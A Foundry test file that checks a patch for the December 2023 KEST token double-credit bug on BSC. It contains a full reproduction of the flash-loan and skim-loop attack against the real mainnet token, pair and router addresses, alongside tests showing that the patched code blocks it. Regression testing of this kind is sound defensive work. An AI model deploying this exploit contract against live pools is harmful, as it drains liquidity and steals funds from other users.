// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the KEST (KEKESANTA) exploit, BSC, Dec 2023.
//
// The bug: KEKESANTA._transfer() runs BOTH fee branches when `from` and `to` are both
// "markets" (the PancakeSwap router and the KEST/WBNB pair). Each branch credits `to`
// with `amount - fee`, while `from` is debited `amount` only once, so a pair -> router
// transfer credits the router twice and mints KEST out of nothing.
//
// The fix (patch/fix.diff): the second branch becomes `else if (isMarket(to))`, so a
// market-to-market transfer is taxed and credited once. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/KEKESANTA.sol) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-12-KEST_exp --match-path test/KEST_patch.sol -vv

interface IKEST is IERC20 {
    function marketWallet() external view returns (address);
    function buyFee() external view returns (uint256);
    function sellFee() external view returns (uint256);
}

ILendingPool constant K_RADIANT = ILendingPool(0xd50Cf00b6e600Dd036Ba8eF475677d816d6c4281);
Uni_Router_V2 constant K_ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IKEST constant K_KEST = IKEST(0x7dda132dd57b773a94E27c5CAA97834A73510429);
IERC20 constant K_WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
Uni_Pair_V2 constant K_PAIR = Uni_Pair_V2(0x2D9fFa7ea5D1aAabA58e60168517b49F57E7f85b);

/// KEST's anti-bot Controller (verified source in the Playground bundle).
interface IKESTController {
    function owner() external view returns (address);
    function setModerator(address user, bool status) external;
}

IKESTController constant K_CONTROLLER = IKESTController(0xb520Ef70AA7480A30BfBbCed1976046E4BbAa2cD);

/// The DeFiHackLabs attack from test/KEST_exp.sol, moved into its own contract (same
/// calls, same amounts) so it can run against both versions.
contract KESTAttacker {
    uint256 private constant flashAmount = 200e18;

    function run() external {
        address[] memory assets = new address[](1);
        assets[0] = address(K_WBNB);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = flashAmount;
        uint256[] memory modes = new uint256[](1);
        modes[0] = 0;
        K_RADIANT.flashLoan(address(this), assets, amounts, modes, address(this), bytes(""), 0);
        K_WBNB.transfer(msg.sender, K_WBNB.balanceOf(address(this)));
    }

    function executeOperation(
        address[] calldata,
        uint256[] calldata,
        uint256[] calldata premiums,
        address,
        bytes calldata
    ) external returns (bool) {
        _attackBody();
        K_WBNB.approve(address(K_RADIANT), flashAmount + premiums[0]);
        return true;
    }

    function _attackBody() internal {
        K_WBNB.approve(address(K_ROUTER), type(uint256).max);
        K_KEST.approve(address(K_ROUTER), type(uint256).max);
        K_PAIR.approve(address(K_ROUTER), type(uint256).max);

        WBNBToKEST(1e16);
        (uint112 reserveKEST, uint112 reserveWBNB,) = K_PAIR.getReserves();
        uint256 amountWBNBtoTransfer = K_ROUTER.quote(K_KEST.balanceOf(address(this)), reserveKEST, reserveWBNB);
        K_WBNB.transfer(address(K_PAIR), amountWBNBtoTransfer);
        K_KEST.transfer(address(K_PAIR), K_KEST.balanceOf(address(this)));
        K_PAIR.mint(address(this));

        uint256 i;
        while (i < 9) {
            WBNBToKEST(K_WBNB.balanceOf(address(this)));
            uint256 cachedKESTBalance = K_KEST.balanceOf(address(this));
            K_KEST.transfer(address(K_PAIR), cachedKESTBalance);
            K_PAIR.skim(address(K_PAIR));
            (reserveKEST, reserveWBNB,) = K_PAIR.getReserves();
            uint256 amountIn = K_KEST.balanceOf(address(K_PAIR)) - reserveKEST;
            uint256 amountOut = K_ROUTER.getAmountOut(amountIn, reserveKEST, reserveWBNB);
            K_PAIR.swap(0, amountOut, address(this), bytes(""));

            amountOut = (cachedKESTBalance * 75) / 100;
            address[] memory path = new address[](2);
            path[0] = address(K_WBNB);
            path[1] = address(K_KEST);
            K_ROUTER.swapTokensForExactTokens(
                amountOut, K_WBNB.balanceOf(address(this)), path, address(K_ROUTER), block.timestamp + 1000
            );

            K_ROUTER.removeLiquidityETHSupportingFeeOnTransferTokens(
                address(K_KEST), 1e15, 1, 1, address(this), block.timestamp + 1000
            );
            KESTToWBNB();
            ++i;
        }
    }

    receive() external payable {}

    function WBNBToKEST(uint256 amount) private {
        address[] memory path = new address[](2);
        path[0] = address(K_WBNB);
        path[1] = address(K_KEST);
        K_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amount, 1, path, address(this), block.timestamp + 1000
        );
    }

    function KESTToWBNB() private {
        address[] memory path = new address[](2);
        path[0] = address(K_KEST);
        path[1] = address(K_WBNB);
        K_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            K_KEST.balanceOf(address(this)), 1, path, address(this), block.timestamp + 1000
        );
    }
}

/// Runs the same attack body without the flash loan (seeded with the same 200 WBNB) and
/// reports what is left, so the loss that makes the repayment fail can be measured.
contract LoopProbe is KESTAttacker {
    function loop() external returns (uint256) {
        _attackBody();
        return K_WBNB.balanceOf(address(this));
    }
}

contract KESTPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x7dda132dd57b773a94e27c5caa97834a73510429.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 34_402_343);
        vm.label(address(K_RADIANT), "Radiant");
        vm.label(address(K_ROUTER), "PancakeRouter");
        vm.label(address(K_KEST), "KEST");
        vm.label(address(K_WBNB), "WBNB");
        vm.label(address(K_PAIR), "KEST_WBNB");
    }

    function _applyPatch() internal {
        vm.etch(address(K_KEST), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _pairWBNB() internal view returns (uint256) {
        return K_WBNB.balanceOf(address(K_PAIR));
    }

    /// Control: on the original code the attack drains the pool's WBNB.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolBefore = _pairWBNB();
        KESTAttacker attacker = new KESTAttacker();
        attacker.run();
        uint256 profit = K_WBNB.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool WBNB before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool WBNB after", _pairWBNB(), 18);
        assertGt(profit, 9 ether, "vulnerable KEST lets the attacker drain the pool");
        assertLt(_pairWBNB(), 1 ether, "pool WBNB drained");
    }

    /// The patched contract: the same attack no longer pays. Without the router's double
    /// credit the loop loses WBNB, the attacker cannot repay the 200.18 WBNB flash loan, and
    /// Radiant's repayment pull reverts; the pool keeps its WBNB and its reserves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = _pairWBNB();
        (uint112 r0Before, uint112 r1Before,) = K_PAIR.getReserves();
        KESTAttacker attacker = new KESTAttacker();
        vm.expectRevert(bytes("SafeERC20: low-level call failed"));
        attacker.run();
        (uint112 r0After, uint112 r1After,) = K_PAIR.getReserves();
        emit log_named_decimal_uint("patched: attacker WBNB profit", WBNB_of(address(this)), 18);
        emit log_named_decimal_uint("patched: pool WBNB before", poolBefore, 18);
        emit log_named_decimal_uint("patched: pool WBNB after", _pairWBNB(), 18);
        assertEq(WBNB_of(address(this)), 0, "attacker must not profit");
        assertEq(_pairWBNB(), poolBefore, "pool WBNB must not be drained");
        assertEq(r0After, r0Before, "KEST reserve unchanged");
        assertEq(r1After, r1Before, "WBNB reserve unchanged");
    }

    /// The loop's leak, measured without the flash-loan repayment: with the patch the same
    /// 9 passes turn 200 WBNB into less than 200 WBNB (the attacker could not repay).
    function test_patched_loopLosesMoney() public {
        _applyPatch();
        LoopProbe probe = new LoopProbe();
        deal(address(K_WBNB), address(probe), 200 ether);
        uint256 endWBNB = probe.loop();
        emit log_named_decimal_uint("patched: WBNB after the 9-pass loop (started with 200)", endWBNB, 18);
        assertLt(endWBNB, 200.18 ether, "cannot repay the flash loan");
    }

    /// Honest trading still works and is taxed exactly once per transfer: a buy credits the
    /// buyer amount - 2%, a sell credits the pair amount - 2%, and the fee goes to marketWallet.
    function test_patched_buyAndSellTaxedOnce() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address mw = K_KEST.marketWallet();
        deal(address(K_WBNB), alice, 1 ether);

        address[] memory path = new address[](2);
        path[0] = address(K_WBNB);
        path[1] = address(K_KEST);
        uint256 pairBefore = K_KEST.balanceOf(address(K_PAIR));
        uint256 mwBefore = K_KEST.balanceOf(mw);
        vm.startPrank(alice);
        K_WBNB.approve(address(K_ROUTER), type(uint256).max);
        K_KEST.approve(address(K_ROUTER), type(uint256).max);
        K_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1 ether, 1, path, alice, block.timestamp);
        vm.stopPrank();
        uint256 out = pairBefore - K_KEST.balanceOf(address(K_PAIR));
        uint256 fee = out * 2 / 100;
        assertGt(out, 0, "bought KEST");
        assertEq(K_KEST.balanceOf(alice), out - fee, "buyer credited amount - 2%");
        assertEq(K_KEST.balanceOf(mw) - mwBefore, fee, "buy fee to marketWallet once");

        uint256 sell = K_KEST.balanceOf(alice) / 2;
        pairBefore = K_KEST.balanceOf(address(K_PAIR));
        mwBefore = K_KEST.balanceOf(mw);
        path[0] = address(K_KEST);
        path[1] = address(K_WBNB);
        vm.prank(alice);
        K_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(sell, 1, path, alice, block.timestamp);
        fee = sell * 2 / 100;
        assertEq(K_KEST.balanceOf(address(K_PAIR)) - pairBefore, sell - fee, "pair credited amount - 2%");
        assertEq(K_KEST.balanceOf(mw) - mwBefore, fee, "sell fee to marketWallet once");
        assertGt(K_WBNB.balanceOf(alice), 0, "seller received WBNB");
    }

    /// The fixed case itself: a pair -> router transfer (a buy routed to the router, as in
    /// the attack's swapTokensForExactTokens) debits the pair `amount`, credits the router
    /// `amount - 2%` once and the fee once, so no KEST is created.
    function test_patched_pairToRouterCreditedOnce() public {
        _applyPatch();
        _allowPairToSend();
        address alice = makeAddr("alice");
        address mw = K_KEST.marketWallet();
        deal(address(K_WBNB), alice, 1 ether);
        address[] memory path = new address[](2);
        path[0] = address(K_WBNB);
        path[1] = address(K_KEST);
        uint256 sumBefore = K_KEST.balanceOf(address(K_PAIR)) + K_KEST.balanceOf(address(K_ROUTER))
            + K_KEST.balanceOf(mw);
        uint256 routerBefore = K_KEST.balanceOf(address(K_ROUTER));
        uint256 pairBefore = K_KEST.balanceOf(address(K_PAIR));
        vm.startPrank(alice);
        K_WBNB.approve(address(K_ROUTER), type(uint256).max);
        K_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1 ether, 1, path, address(K_ROUTER), block.timestamp);
        vm.stopPrank();
        uint256 out = pairBefore - K_KEST.balanceOf(address(K_PAIR));
        uint256 sumAfter = K_KEST.balanceOf(address(K_PAIR)) + K_KEST.balanceOf(address(K_ROUTER))
            + K_KEST.balanceOf(mw);
        emit log_named_decimal_uint("patched: KEST out of the pair", out, 18);
        emit log_named_decimal_uint("patched: router credited", K_KEST.balanceOf(address(K_ROUTER)) - routerBefore, 18);
        assertEq(K_KEST.balanceOf(address(K_ROUTER)) - routerBefore, out - out * 2 / 100, "router credited once");
        assertEq(sumAfter, sumBefore, "no KEST created");
    }

    /// Control for the same transfer on the original code: the router is credited twice.
    function test_vulnerable_pairToRouterCreditedTwice() public {
        _allowPairToSend();
        address alice = makeAddr("alice");
        deal(address(K_WBNB), alice, 1 ether);
        address[] memory path = new address[](2);
        path[0] = address(K_WBNB);
        path[1] = address(K_KEST);
        uint256 routerBefore = K_KEST.balanceOf(address(K_ROUTER));
        uint256 pairBefore = K_KEST.balanceOf(address(K_PAIR));
        vm.startPrank(alice);
        K_WBNB.approve(address(K_ROUTER), type(uint256).max);
        K_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1 ether, 1, path, address(K_ROUTER), block.timestamp);
        vm.stopPrank();
        uint256 out = pairBefore - K_KEST.balanceOf(address(K_PAIR));
        emit log_named_decimal_uint("vulnerable: KEST out of the pair", out, 18);
        emit log_named_decimal_uint("vulnerable: router credited", K_KEST.balanceOf(address(K_ROUTER)) - routerBefore, 18);
        assertEq(K_KEST.balanceOf(address(K_ROUTER)) - routerBefore, 2 * (out - out * 2 / 100), "router credited twice");
    }

    /// KEST's anti-bot Controller only lets the pair send to another market address (the
    /// router) up to the amount it last "bought". That check is unrelated to the fix; the
    /// Controller owner makes the pair a moderator (a real admin call) so an ordinary
    /// pair -> router transfer goes through in these two tests.
    function _allowPairToSend() internal {
        vm.prank(K_CONTROLLER.owner());
        K_CONTROLLER.setModerator(address(K_PAIR), true);
    }

    function WBNB_of(address a) internal view returns (uint256) {
        return K_WBNB.balanceOf(a);
    }
}
